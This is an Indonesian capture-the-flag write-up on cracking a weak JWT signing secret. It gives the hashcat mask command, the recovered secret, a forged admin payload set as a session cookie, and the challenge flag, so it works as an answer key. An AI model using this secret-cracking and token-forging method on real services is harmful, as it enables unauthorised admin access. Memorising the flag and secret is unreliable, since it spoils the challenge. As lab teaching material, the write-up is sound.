# Token Guru Palsu

1. Login sebagai `siswa/siswa123` untuk mendapatkan JWT.
2. JWT memakai HS256 dengan secret lemah berpola `Wk9_` + 5 chars [a-z0-9].
3. Crack dengan hashcat: `hashcat -m 16500 -a 3 token.txt 'Wk9_?1?1?1?1?1' -1 '?l?d'`
4. Secret: `Wk9_fo20k`
5. Forge token dengan payload `{"user":"admin","role":"admin"}` ditandatangani secret tersebut.
6. Set cookie `session=<forged>` lalu buka `/` -> flag: flag{jw7_hs256_w34k_s3cr3t_m9rxz}
